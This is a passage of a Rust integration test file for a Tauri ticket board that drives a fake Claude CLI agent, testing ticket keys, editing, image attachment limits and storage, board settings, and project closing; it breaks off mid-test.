//! Integration tests of the board: real git repositories and the fake `claude` CLI, which plays a
//! ticket's agent as its title says: [ok] (every criterion met at once), [jamais] (none ever),
//! [sans-bilan] (no report), [lent] (a turn that lasts), [recette] (a launch recipe), [question]
//! (a question first), [fin-d-abord] (an interrupted turn's end read before the interrupt's
//! answer), [commite] (its work committed, every file of its folder included), [tenace] (a process
//! that lasts 5 s once its input is closed), [message-libre] (Haiku's commit message out of form);
//! by default criterion n is met from loop n on. Pushes go to a local bare repository, and pull
//! requests to the fake `gh` (tests/fixtures/fake-gh.cmd), or to none.

use crate::board::{TurnEnd, LIMIT_PAUSE_MS};
use crate::core::{AgentOptions, Core, RESUME_MARGIN_MS};
use crate::core_tests::{
    commit_change, config_dirs, extra_account, git, harness, ignore, naming_asked, second_account,
    wt_step, Harness,
};
use crate::model::*;
use crate::testlaunch;
use crate::tickets::{error_reason, DraftFile, DraftImage, TicketDraft};
use crate::usage::Reading;
use base64::Engine;
use serde_json::{json, Value};
use std::path::{Path, PathBuf};
use std::sync::atomic::Ordering;
use std::sync::Arc;
use std::time::Duration;
use tauri::test::mock_app;

pub(crate) fn draft(title: &str, criteria: &[&str], max_loops: u32) -> TicketDraft {
    TicketDraft {
        title: title.into(),
        description: String::new(),
        criteria: criteria.iter().map(|c| c.to_string()).collect(),
        max_loops,
        after: Vec::new(),
        branch: String::new(),
        images: None,
        files: None,
        engine: None,
        ..Default::default()
    }
}

/// The text of a user message's content: itself, or its text blocks (after the images).
fn text_of(content: &Value) -> String {
    match content.as_array() {
        Some(blocks) => blocks
            .iter()
            .filter_map(|b| b["text"].as_str())
            .collect::<Vec<_>>()
            .join("\n"),
        None => content.as_str().unwrap_or_default().to_string(),
    }
}

/// The start of a PNG: what makes its content one.
const PNG: &[u8] = b"\x89PNG\r\n\x1a\n-capture";

/// A PNG of `size` bytes.
fn png_of(size: usize) -> Vec<u8> {
    let mut bytes = PNG.to_vec();
    bytes.resize(size, 7);
    bytes
}

fn b64(bytes: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

/// An image pasted in a ticket's form.
fn new_image(name: &str, media_type: &str, bytes: &[u8]) -> DraftImage {
    DraftImage {
        name: name.into(),
        media_type: media_type.into(),
        data: b64(bytes),
        ..Default::default()
    }
}

/// An image the ticket has, kept by its form.
fn kept(image: &TicketImage) -> DraftImage {
    DraftImage {
        name: image.name.clone(),
        media_type: image.media_type.clone(),
        file: image.file.clone(),
        ..Default::default()
    }
}

/// The names and types of a ticket's images.
fn named(images: &[TicketImage]) -> Vec<(&str, &str)> {
    images
        .iter()
        .map(|i| (i.name.as_str(), i.media_type.as_str()))
        .collect()
}

/// The files of the ticket's folder, by name.
fn files_of(dir: &Path) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir)
        .map(|d| {
            d.map(|e| e.unwrap().file_name().to_string_lossy().to_string())
                .collect()
        })
        .unwrap_or_default();
    names.sort();
    names
}

/// A file joined in a ticket's form, as the window does: copied in the drafts at once, then named
/// by the path of that copy.
fn joined(h: &Harness, name: &str, bytes: &[u8]) -> DraftFile {
    let copy = crate::attachfiles_tests::copy(h, "draft", name, bytes);
    DraftFile {
        name: copy.name,
        path: copy.path,
        ..Default::default()
    }
}

/// A file the ticket has, kept by its form.
fn kept_file(f: &TicketFile) -> DraftFile {
    DraftFile {
        name: f.name.clone(),
        file: f.file.clone(),
        ..Default::default()
    }
}

/// Where the ticket's file is (`<uniq>/<name>` under the ticket's `files` folder).
fn file_path(h: &Harness, ticket_id: &str, f: &TicketFile) -> PathBuf {
    let (uniq, name) = f.file.split_once('/').unwrap();
    h.core.data.ticket_files(ticket_id).join(uniq).join(name)
}

/// The `<uniq>/<name>` of every file under the ticket's `files` folder, sorted.
fn ticket_files_on_disk(h: &Harness, ticket_id: &str) -> Vec<String> {
    let mut out = Vec::new();
    let root = h.core.data.ticket_files(ticket_id);
    for uniq in files_of(&root) {
        for name in files_of(&root.join(&uniq)) {
            out.push(format!("{uniq}/{name}"));
        }
    }
    out
}

/// What is left in the drafts' folder: the copies a form made and nobody took.
fn drafts_left(h: &Harness) -> Vec<String> {
    files_of(&h.core.data.drafts_files())
}

/// `file` as old as `days` days.
fn aged(file: &Path, days: u64) {
    std::fs::File::options()
        .write(true)
        .open(file)
        .unwrap()
        .set_modified(std::time::SystemTime::now() - Duration::from_secs(days * 24 * 3600))
        .unwrap();
}

/// `draft`, coming after the tickets `after`.
fn draft_after(title: &str, after: &[&Ticket]) -> TicketDraft {
    TicketDraft {
        after: after.iter().map(|t| t.id.clone()).collect(),
        ..draft(title, &[], 5)
    }
}

impl Harness {
    pub(crate) fn ticket(&self, id: &str) -> Ticket {
        self.core.ticket(id).unwrap()
    }

    pub(crate) fn set_board(&self, project_id: &str, f: impl FnOnce(&mut BoardSettings)) {
        let mut s = self.core.project(project_id).unwrap().board;
        f(&mut s);
        self.core.board_set(project_id, s).unwrap();
    }

    pub(crate) async fn wait_ticket(&self, id: &str, what: &str, pred: impl Fn(&Ticket) -> bool) {
        self.wait(what, |h| pred(&h.ticket(id))).await
    }

    pub(crate) fn agent_of(&self, ticket_id: &str) -> AgentMeta {
        self.agent(self.ticket(ticket_id).agent_id.as_deref().unwrap())
    }

    pub(crate) fn worktree_of(&self, ticket_id: &str) -> PathBuf {
        PathBuf::from(self.agent_of(ticket_id).worktree.unwrap().path)
    }

    fn last_sent(&self, dir: &Path) -> String {
        text_of(&self.stdin_messages(dir).last().unwrap()["message"]["content"])
    }

    /// The ticket's agent has hit the usage limit and waits for its automatic resume. Whenever the
    /// board reads that turn, before or after what the test does next, the outcome is the same
    /// (see `a_turn_stopped_by_the_usage_limit_leaves_a_blocked_ticket_as_it_is`).
    async fn wait_resume_planned(&self, ticket_id: &str) {
        self.wait("resume planned", |h| {
            h.ticket(ticket_id)
                .agent_id
                .is_some_and(|id| h.agent(&id).resume_at.is_some())
        })
        .await
    }

    /// No scheduling pass is queued or running.
    pub(crate) async fn wait_board_idle(&self) {
        self.wait("no scheduling pass queued", |h| {
            h.core.passes_queued.load(Ordering::SeqCst) == 0
        })
        .await
    }

    /// The app's settings changed by `f`, saved as the window does.
    pub(crate) fn set_settings(&self, f: impl FnOnce(&mut Settings)) {
        let mut s = self.core.settings.read().clone();
        f(&mut s);
        self.core.save_settings(s).unwrap();
    }

    /// The autopilot's pauses the window was told of, in order (null: over).
    fn pauses(&self) -> Vec<Value> {
        self.events
            .lock()
            .iter()
            .filter(|e| e["type"] == "autopilotPause")
            .map(|e| e["pause"].clone())
            .collect()
    }

    /// The autopilot's clock `ms` ahead of the real one, and its timer's look at its pause then.
    fn pause_tick_after(&self, ms: i64) {
        self.core.clock_ahead.store(ms, Ordering::SeqCst);
        self.core.pause_tick();
    }

    /// The autopilot's clock at `when` (ms since epoch), and its timer's look at its pause then.
    /// A jump of a fixed length from now lands further each second the test takes under load; at
    /// a moment of the pause ("a minute before its end"), it lands there whatever the machine did.
    fn pause_tick_at(&self, when: i64) {
        self.pause_tick_after(when - now_ms());
    }

    /// The quota of every account has been read since the last turn that ended on it. The fake
    /// CLI reads its quotas out in a frame of their own, right after a turn's `result`: a turn
    /// seen over may not have had it applied yet, and a quota the test sets then is read over by
    /// it (12 % and 34 %). The turns that met the usage limit (their reading comes before their
    /// end) or failed (an API error has none) are left out.
    fn quotas_read_since_turns(&self) -> bool {
        let handles: Vec<_> = self.core.agents.read().values().cloned().collect();
        let turns: Vec<(String, i64)> = handles
            .iter()
            .filter_map(|h| {
                let mut rt = h.lock();
                let ended = rt
                    .conv
                    .items()
                    .iter()
                    .filter(|i| i["kind"] == "turn" && i["limited"] != true && i["isError"] != true)
                    .filter_map(|i| i["ts"].as_i64())
                    .max()?;
                Some((rt.meta.id.clone(), ended))
            })
            .collect();
        turns.iter().all(|(id, ended)| {
            let account = self.core.account_of(id);
            self.core
                .usage
                .lock()
                .account(&account)
                .is_some_and(|a| a.updated_at >= *ended)
        })
    }

    /// Waits until the quotas were read after the turns that ended (`quotas_read_since_turns`).
    pub(crate) async fn wait_quotas_read(&self) {
        self.wait("the quota read after the turns", |h| {
            h.quotas_read_since_turns()
        })
        .await
    }

    /// `reading` of the account's quota, set once the turns that ended have had theirs read: the
    /// one the fake CLI sends right after a turn would otherwise come after it, and replace it.
    pub(crate) async fn record_usage(&self, account: &str, reading: Reading) {
        self.wait_quotas_read().await;
        self.core.record_usage(account, reading);
    }

    /// Claude Code can no longer be found: no agent process starts.
    pub(crate) fn lose_claude(&self) {
        self.core.settings.write().claude_path =
            self.dir.join("absent.cmd").to_string_lossy().to_string();
    }

    /// Waits until the fake CLI in `dir` read a message starting with `start` (it logs what it
    /// reads: right after a send, it may not have yet).
    pub(crate) async fn wait_sent(&self, dir: &Path, start: &str) {
        self.wait("message read by the agent", |h| {
            h.stdin_messages(dir)
                .iter()
                .any(|m| text_of(&m["message"]["content"]).starts_with(start))
        })
        .await
    }

    /// For a while (what it takes a late turn end to be read), no alert is raised.
    async fn stays_quiet(&self) {
        for _ in 0..50 {
            assert!(self.alerts().is_empty(), "{:?}", self.alerts());
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        self.wait_board_idle().await;
        assert!(self.alerts().is_empty(), "{:?}", self.alerts());
    }

    /// A plain agent of the project (no worktree, no protocol: the fake CLI only echoes) that
    /// already took a message, its turn over and the quota the fake CLI read out after it applied.
    async fn agent_that_worked(&self, project_id: &str) -> String {
        let a = self
            .core
            .create_agent_with(project_id, AgentOptions::default())
            .await
            .unwrap()
            .meta
            .id;
        self.core
            .send_message(&a, "Bonjour".into(), vec![])
            .await
            .unwrap();
        self.wait("its turn over", |h| {
            let m = h.agent(&a);
            m.prompts == 1 && m.status == AgentStatus::Done
        })
        .await;
        self.wait_quotas_read().await;
        a
    }
}

/// Waits until the ticket's agent is running a turn.
pub(crate) async fn wait_running(h: &Harness, ticket_id: &str) -> String {
    h.wait("turn running", |h| {
        h.ticket(ticket_id)
            .agent_id
            .is_some_and(|id| h.agent(&id).status == AgentStatus::Running)
    })
    .await;
    h.ticket(ticket_id).agent_id.unwrap()
}

/// The texts of the user messages in the agent's conversation.
fn user_texts(core: &Core<tauri::test::MockRuntime>, agent_id: &str) -> Vec<String> {
    core.agent(agent_id)
        .unwrap()
        .lock()
        .conv
        .items()
        .iter()
        .filter(|i| i["kind"] == "user")
        .map(|i| i["text"].as_str().unwrap_or_default().to_string())
        .collect()
}

/// A hook of `repo` that fails every checkout, a new worktree's included, on several lines.
fn fail_checkouts(repo: &Path) {
    let hook = repo.join(".git").join("hooks").join("post-checkout");
    std::fs::write(
        &hook,
        "#!/bin/sh\necho 'ligne un' >&2\necho 'ligne deux' >&2\nexit 1\n",
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
}

/// What the app answers when Claude Code cannot be found (with its repair, ESC-133), cut as a block's reason is
/// (`board::first_line`, 200 bytes: the Linux message, its install command and « Comptes et harness », is longer).
fn no_claude() -> String {
    format!(
        "Erreur : {}",
        crate::text::truncate(
            &crate::engine::missing_line(EngineId::CLAUDE, crate::i18n::Lang::Fr),
            200
        )
    )
}

#[tokio::test]
async fn tickets_get_keys_from_the_project_that_are_never_reused() {
    let h = harness("tk-create");
    let (p, _) = h.project(false).await;
    // Kept "À faire": no agent starts in these tests.
    h.set_board(&p.id, |s| s.autopilot = false);
    let a = h
        .core
        .ticket_create(
            &p.id,
            draft(
                "Limiter les tentatives",
                &["5 essais par IP", " ", "Réponse 429"],
                8,
            ),
        )
        .await
        .unwrap();
    assert_eq!(
        (a.key.as_str(), a.column, a.max_loops),
        ("DEM-1", Column::Todo, 8)
    );
    let texts = |t: &Ticket| {
        t.criteria
            .iter()
            .map(|c| c.text.clone())
            .collect::<Vec<_>>()
    };
    assert_eq!(texts(&a), ["5 essais par IP", "Réponse 429"]);
    let b = h
        .core
        .ticket_create(&p.id, draft("  Sans critère ", &[], 4))
        .await
        .unwrap();
    assert_eq!(
        (b.key.as_str(), b.title.as_str(), b.max_loops),
        ("DEM-2", "Sans critère", 5)
    );
    assert_eq!(
        texts(&b),
        ["Implémentation conforme au ticket", "Tests verts"]
    );
    assert!(b.rank > a.rank);
    // The prefix and the target are fixed by the first ticket; a deleted number is never reused.
    let board = h.core.project(&p.id).unwrap().board;
    assert_eq!(
        (
            board.prefix.as_str(),
            board.target.as_str(),
            board.next_number
        ),
        ("DEM", "main", 3)
    );
    h.core.ticket_delete(&b.id).await.unwrap();
    h.core
        .update_project(Project {
            name: "Zèbre".into(),
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let c = h
        .core
        .ticket_create(&p.id, draft("Encore", &[], 5))
        .await
        .unwrap();
    assert_eq!(c.key, "DEM-3");
    assert!(h
        .core
        .ticket_create(&p.id, draft("   ", &[], 5))
        .await
        .is_err());
    let events = h.events.lock();
    assert!(events
        .iter()
        .any(|e| e["type"] == "ticket" && e["ticket"]["key"] == "DEM-1"));
    assert!(events
        .iter()
        .any(|e| e["type"] == "ticketRemoved" && e["id"] == b.id.as_str()));
    assert!(events
        .iter()
        .any(|e| e["type"] == "project" && e["project"]["board"]["prefix"] == "DEM"));
}

#[tokio::test]
async fn a_ticket_to_do_is_edited_prioritized_and_deleted() {
    let h = harness("tk-edit");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let a = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Deux", &[], 5))
        .await
        .unwrap();
    let edited = h
        .core
        .ticket_update(
            &a.id,
            TicketDraft {
                description: "Contexte".into(),
                ..draft("Un, précisé", &["Critère A"], 3)
            },
        )
        .unwrap();
    assert_eq!(
        (
            edited.title.as_str(),
            edited.description.as_str(),
            edited.max_loops,
            edited.key.as_str()
        ),
        ("Un, précisé", "Contexte", 3, "DEM-1")
    );
    h.core.ticket_prioritize(&b.id).unwrap();
    assert!(h.ticket(&b.id).rank < h.ticket(&a.id).rank);
    // Only a ticket "À faire" is edited.
    h.core
        .tickets
        .write()
        .iter_mut()
        .find(|t| t.id == a.id)
        .unwrap()
        .column = Column::Review;
    assert!(h.core.ticket_update(&a.id, draft("Non", &[], 5)).is_err());
    h.core.ticket_delete(&b.id).await.unwrap();
    assert!(h.core.ticket(&b.id).is_err());
}

#[tokio::test]
async fn a_tickets_images_are_files_of_its_folder_out_of_its_json_and_go_with_it() {
    let h = harness("tk-images");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let png = b"\x89PNG\r\n\x1a\ncapture";
    let jpg = b"\xff\xd8\xffmaquette";
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![
                    new_image("capture.png", "image/png", png),
                    new_image("maquette.jpg", "image/jpeg", jpg),
                ]),
                ..draft("Corriger le bouton", &[], 5)
            },
        )
        .await
        .unwrap();
    let dir = h.core.data.ticket_dir(&t.id);
    assert!(dir.starts_with(h.core.data.tickets()));
    assert_eq!(
        named(&t.images),
        [("capture.png", "image/png"), ("maquette.jpg", "image/jpeg")]
    );
    assert_eq!(std::fs::read(dir.join(&t.images[0].file)).unwrap(), png);
    assert_eq!(std::fs::read(dir.join(&t.images[1].file)).unwrap(), jpg);
    // The JSON of the tickets names them, without their content.
    let json = serde_json::to_string(&h.ticket(&t.id)).unwrap();
    assert!(
        json.contains("capture.png") && !json.contains(&b64(png)) && !json.contains(&b64(jpg)),
        "{json}"
    );
    // The form of the ticket, edited, shows them.
    let shown = h.core.ticket_images(&t.id).unwrap();
    assert_eq!(
        shown
            .iter()
            .map(|i| (
                i.file.as_str(),
                i.name.as_str(),
                i.media_type.as_str(),
                i.data.as_str()
            ))
            .collect::<Vec<_>>(),
        [
            (
                t.images[0].file.as_str(),
                "capture.png",
                "image/png",
                b64(png).as_str()
            ),
            (
                t.images[1].file.as_str(),
                "maquette.jpg",
                "image/jpeg",
                b64(jpg).as_str()
            ),
        ]
    );
    // Edited without a word of its images (the tools of the MCP server), it keeps them.
    let same = h
        .core
        .ticket_update(&t.id, draft("Corriger le bouton bleu", &[], 5))
        .unwrap();
    assert_eq!(same.images, t.images);
    // Edited in its window: the first one kept, the second taken away, a third one pasted.
    let gif = b"GIF89a-schema";
    let edited = h
        .core
        .ticket_update(
            &t.id,
            TicketDraft {
                images: Some(vec![
                    kept(&t.images[0]),
                    new_image("schema.gif", "image/gif", gif),
                ]),
                ..draft("Corriger le bouton bleu", &[], 5)
            },
        )
        .unwrap();
    assert_eq!(
        named(&edited.images),
        [("capture.png", "image/png"), ("schema.gif", "image/gif")]
    );
    assert_eq!(edited.images[0], t.images[0]);
    assert_eq!(
        std::fs::read(dir.join(&edited.images[1].file)).unwrap(),
        gif
    );
    let mut left = vec![edited.images[0].file.clone(), edited.images[1].file.clone()];
    left.sort();
    assert_eq!(files_of(&dir), left);
    // All taken away: so is the folder.
    let bare = h
        .core
        .ticket_update(
            &t.id,
            TicketDraft {
                images: Some(vec![]),
                ..draft("Corriger le bouton bleu", &[], 5)
            },
        )
        .unwrap();
    assert!(bare.images.is_empty());
    assert!(!dir.exists());
    // A ticket deleted takes its images with it.
    let u = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![new_image("capture.png", "image/png", png)]),
                ..draft("Autre", &[], 5)
            },
        )
        .await
        .unwrap();
    let other = h.core.data.ticket_dir(&u.id);
    assert_eq!(files_of(&other).len(), 1);
    h.core.ticket_delete(&u.id).await.unwrap();
    assert!(!other.exists());
}

#[tokio::test]
async fn saving_a_tickets_images_lets_go_of_its_own_files_alone() {
    let h = harness("tk-images-own");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![new_image("a.png", "image/png", PNG)]),
                ..draft("Un", &[], 5)
            },
        )
        .await
        .unwrap();
    let dir = h.core.data.ticket_dir(&t.id);
    // What another save of the same ticket wrote meanwhile, not in its list yet.
    std::fs::write(dir.join("autre.png"), PNG).unwrap();
    let with = |images: Vec<DraftImage>| TicketDraft {
        images: Some(images),
        ..draft("Un", &[], 5)
    };
    // Refused: what it wrote goes, nothing else.
    assert!(h
        .core
        .ticket_update(
            &t.id,
            with(vec![
                new_image("b.png", "image/png", PNG),
                new_image("c.bmp", "image/bmp", b"BM")
            ])
        )
        .is_err());
    let mut left = vec![t.images[0].file.clone(), "autre.png".to_string()];
    left.sort();
    assert_eq!(files_of(&dir), left);
    // Saved: the image taken away goes, the other save's file stays.
    let saved = h
        .core
        .ticket_update(&t.id, with(vec![new_image("b.png", "image/png", PNG)]))
        .unwrap();
    let mut left = vec![saved.images[0].file.clone(), "autre.png".to_string()];
    left.sort();
    assert_eq!(files_of(&dir), left);
    // Refused once under way: the same.
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Review;
            Ok(())
        })
        .unwrap();
    assert!(h.core.ticket_update(&t.id, with(vec![])).is_err());
    assert_eq!(files_of(&dir), left);
}

#[tokio::test]
async fn a_tickets_images_have_the_formats_and_limits_of_the_chats_attachments() {
    const MB: usize = 1024 * 1024;
    let h = harness("tk-images-limits");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let refused = |images: Vec<DraftImage>| {
        let (core, id) = (h.core.clone(), p.id.clone());
        async move {
            core.ticket_create(
                &id,
                TicketDraft {
                    images: Some(images),
                    ..draft("Refusé", &[], 5)
                },
            )
            .await
            .unwrap_err()
            .to_string()
        }
    };
    // The formats the API reads, and no other file.
    let e = refused(vec![new_image("plan.bmp", "image/bmp", b"BM")]).await;
    assert!(
        e.contains("« plan.bmp »") && e.contains("PNG, JPEG, GIF"),
        "{e}"
    );
    let e = refused(vec![new_image("notes.pdf", "application/pdf", b"%PDF")]).await;
    assert!(e.contains("« notes.pdf »"), "{e}");
    // 5 MB an image, 18 MB in all.
    let e = refused(vec![new_image(
        "photo.png",
        "image/png",
        &png_of(5 * MB + 1),
    )])
    .await;
    assert_eq!(e, "photo.png dépasse 5 Mo");
    let four = (0..4)
        .map(|i| new_image(&format!("{i}.png"), "image/png", &png_of(5 * MB)))
        .collect();
    let e = refused(four).await;
    assert!(e.contains("18 Mo en tout"), "{e}");
    // Content that is not base64.
    let e = refused(vec![DraftImage {
        name: "abime.png".into(),
        media_type: "image/png".into(),
        data: "pas du base64 !".into(),
        ..Default::default()
    }])
    .await;
    assert!(e.contains("abime.png"), "{e}");
    // None of them used a key up, nor left a file.
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![new_image("photo.png", "image/png", &png_of(5 * MB))]),
                ..draft("Accepté", &[], 5)
            },
        )
        .await
        .unwrap();
    assert_eq!(t.key, "DEM-1");
    assert_eq!(
        files_of(&h.core.data.tickets()),
        std::slice::from_ref(&t.id)
    );
    let dir = h.core.data.ticket_dir(&t.id);
    assert_eq!(files_of(&dir), [t.images[0].file.clone()]);
    // An edit refused leaves the ticket's images as they were, and no file behind.
    let with = |images: Vec<DraftImage>| TicketDraft {
        images: Some(images),
        ..draft("Accepté", &[], 5)
    };
    assert!(h
        .core
        .ticket_update(
            &t.id,
            with(vec![
                kept(&t.images[0]),
                new_image("a.bmp", "image/bmp", b"BM")
            ])
        )
        .is_err());
    let e = h
        .core
        .ticket_update(
            &t.id,
            with(
                (0..3)
                    .map(|i| new_image(&format!("{i}.png"), "image/png", &png_of(5 * MB)))
                    .chain([kept(&t.images[0])])
                    .collect(),
            ),
        )
        .unwrap_err();
    assert!(e.to_string().contains("18 Mo en tout"), "{e}");
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Review;
            Ok(())
        })
        .unwrap();
    assert!(h
        .core
        .ticket_update(&t.id, with(vec![new_image("b.png", "image/png", PNG)]))
        .is_err());
    assert_eq!(h.ticket(&t.id).images, t.images);
    assert_eq!(files_of(&dir), [t.images[0].file.clone()]);
}

#[tokio::test]
async fn a_ticket_takes_twenty_images_at_most_and_a_refusal_uses_no_key() {
    let h = harness("tk-images-count");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let small = |n: usize| -> Vec<DraftImage> {
        (0..n)
            .map(|i| new_image(&format!("{i}.png"), "image/png", PNG))
            .collect()
    };
    let with = |images: Vec<DraftImage>, title: &str| TicketDraft {
        images: Some(images),
        ..draft(title, &[], 5)
    };
    let e = h
        .core
        .ticket_create(&p.id, with(small(21), "Trop"))
        .await
        .unwrap_err();
    assert_eq!(e.to_string(), "Un ticket prend 20 images au plus.");
    // Neither a ticket, nor a folder, nor a key.
    assert!(h.core.tickets.read().is_empty());
    let tickets = h.core.data.tickets();
    assert!(files_of(&tickets).is_empty(), "{:?}", files_of(&tickets));
    let t = h
        .core
        .ticket_create(&p.id, with(small(20), "Vingt"))
        .await
        .unwrap();
    assert_eq!(t.key, "DEM-1");
    assert_eq!(t.images.len(), 20);
    // An edit past 20 is refused, the ticket keeps its images and no file comes of it.
    let dir = h.core.data.ticket_dir(&t.id);
    let before = files_of(&dir);
    let more: Vec<DraftImage> = t.images.iter().map(kept).chain(small(1)).collect();
    let e = h
        .core
        .ticket_update(&t.id, with(more, "Vingt"))
        .unwrap_err();
    assert_eq!(e.to_string(), "Un ticket prend 20 images au plus.");
    assert_eq!(h.ticket(&t.id).images, t.images);
    assert_eq!(files_of(&dir), before);
}

#[tokio::test]
async fn a_deleted_tickets_folder_goes_once_the_state_without_it_is_saved() {
    let h = harness("tk-images-delete-saved");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![new_image("a.png", "image/png", PNG)]),
                ..draft("Avec image", &[], 5)
            },
        )
        .await
        .unwrap();
    h.core.save_now();
    let state = || std::fs::read_to_string(h.core.data.state_file()).unwrap();
    assert!(state().contains(&t.id), "{}", state());
    let dir = h.core.data.ticket_dir(&t.id);
    assert!(dir.exists());
    h.core.ticket_delete(&t.id).await.unwrap();
    // No wait for the background save: a crash now must not bring the ticket back without them.
    assert!(!state().contains(&t.id), "the saved state still has it");
    assert!(!dir.exists());
    // One without images leaves the save to the background.
    let bare = h
        .core
        .ticket_create(&p.id, draft("Sans image", &[], 5))
        .await
        .unwrap();
    h.core.save_now();
    h.core.ticket_delete(&bare.id).await.unwrap();
    assert!(state().contains(&bare.id));
}

#[tokio::test]
async fn images_that_cannot_be_written_use_no_key_up_and_leave_no_folder() {
    let h = harness("tk-images-key");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let with_image = |title: &str| TicketDraft {
        images: Some(vec![new_image("a.png", "image/png", PNG)]),
        ..draft(title, &[], 5)
    };
    let tickets = h.core.data.tickets();
    // Refused once the images are written (no branch to target on a detached HEAD): they go.
    git(&r, &["checkout", "-q", "--detach"]);
    let e = h
        .core
        .ticket_create(&p.id, with_image("Sans branche"))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("aucune branche"), "{e}");
    assert!(files_of(&tickets).is_empty(), "{:?}", files_of(&tickets));
    git(&r, &["checkout", "-q", "main"]);
    // The tickets' folder is a file: nothing can be written in it.
    let _ = std::fs::remove_dir_all(&tickets);
    std::fs::write(&tickets, b"x").unwrap();
    let e = h
        .core
        .ticket_create(&p.id, with_image("Refusé"))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("a.png"), "{e}");
    assert!(h.core.tickets.read().is_empty());
    std::fs::remove_file(&tickets).unwrap();
    // No key went with it.
    let t = h
        .core
        .ticket_create(&p.id, with_image("Accepté"))
        .await
        .unwrap();
    assert_eq!(t.key, "DEM-1");
    assert_eq!(files_of(&tickets), std::slice::from_ref(&t.id));
}

#[tokio::test]
async fn the_board_settings_stay_within_bounds_and_keep_the_tickets_key() {
    let h = harness("tk-settings");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    h.core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    // The window sends what it knew before the first ticket: the prefix and the number stay.
    let saved = h
        .core
        .board_set(
            &p.id,
            BoardSettings {
                action: "pr".into(),
                strategy: "rebase".into(),
                conflict: "agent".into(),
                max_parallel: 9,
                autopilot: false,
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(
        (saved.board.action.as_str(), saved.board.max_parallel),
        ("pr", 6)
    );
    // Valid choices are kept as they are.
    assert_eq!(
        (saved.board.strategy.as_str(), saved.board.conflict.as_str()),
        ("rebase", "agent")
    );
    assert_eq!(
        (saved.board.prefix.as_str(), saved.board.next_number),
        ("DEM", 2)
    );
    // That copy had no target either: the one the first ticket fixed stays.
    assert_eq!(saved.board.target, "main");
    // Anything else than the known choices falls back to the defaults.
    let saved = h
        .core
        .board_set(
            &p.id,
            BoardSettings {
                action: "x".into(),
                strategy: "y".into(),
                conflict: "z".into(),
                target: "  ".into(),
                autopilot: false,
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(
        (
            saved.board.target.as_str(),
            saved.board.action.as_str(),
            saved.board.strategy.as_str(),
            saved.board.conflict.as_str()
        ),
        ("main", "merge", "squash", "ask")
    );
    assert_eq!(h.core.project(&p.id).unwrap().board, saved.board);
    // A target the window picked is kept, trimmed.
    let saved = h
        .core
        .board_set(
            &p.id,
            BoardSettings {
                target: " develop ".into(),
                autopilot: false,
                ..Default::default()
            },
        )
        .unwrap();
    assert_eq!(saved.board.target, "develop");
    git(&r, &["branch", "aaa"]);
    assert_eq!(h.core.git_branches(&p.id).await.unwrap(), ["main", "aaa"]);
}

#[tokio::test]
async fn closing_a_project_keeps_its_tickets_and_their_images_until_its_history_is_erased() {
    let h = harness("tk-close");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let with_image = || TicketDraft {
        images: Some(vec![new_image("capture.png", "image/png", PNG)]),
        ..draft("Un", &[], 5)
    };
    let t = h.core.ticket_create(&p.id, with_image()).await.unwrap();
    let dir = h.core.data.ticket_dir(&t.id);
    assert!(dir.exists());
    h.core.remove_project(&p.id, false).await.unwrap();
    assert!(h.core.ticket(&t.id).is_err());
    assert!(h
        .events
        .lock()
        .iter()
        .any(|e| e["type"] == "ticketRemoved" && e["id"] == t.id.as_str()));
    // They leave the board, not the history of the closed project: their images stay with it.
    let closed = h.core.closed_projects();
    assert_eq!((closed.len(), closed[0].tickets), (1, 1));
    assert!(dir.exists());
    // Its size on the disk counts them.
    let file = std::fs::metadata(h.core.data.closed_project_file(&p.id))
        .unwrap()
        .len();
    assert!(
        closed[0].size >= file + PNG.len() as u64,
        "{} < {file} + {}",
        closed[0].size,
        PNG.len()
    );

    // Its folder added again: the ticket is back, its images readable as before.
    let back = h
        .core
        .create_project(&r.to_string_lossy(), "", "", false, None, true)
        .await
        .unwrap();
    assert_eq!(back.id, p.id);
    let shown = h.core.ticket_images(&t.id).unwrap();
    assert_eq!(
        shown
            .iter()
            .map(|i| (i.name.as_str(), i.media_type.as_str(), i.data.clone()))
            .collect::<Vec<_>>(),
        [("capture.png", "image/png", b64(PNG))]
    );

    // Closed with its history erased: the images go with it.
    h.core.remove_project(&p.id, true).await.unwrap();
    assert!(!dir.exists());

    // Erased once closed (« Effacer l'historique »): the same.
    let q = h
        .core
        .create_project(&r.to_string_lossy(), "", "", false, None, true)
        .await
        .unwrap();
    let u = h.core.ticket_create(&q.id, with_image()).await.unwrap();
    let dir = h.core.data.ticket_dir(&u.id);
    h.core.remove_project(&q.id, false).await.unwrap();
    assert!(dir.exists());
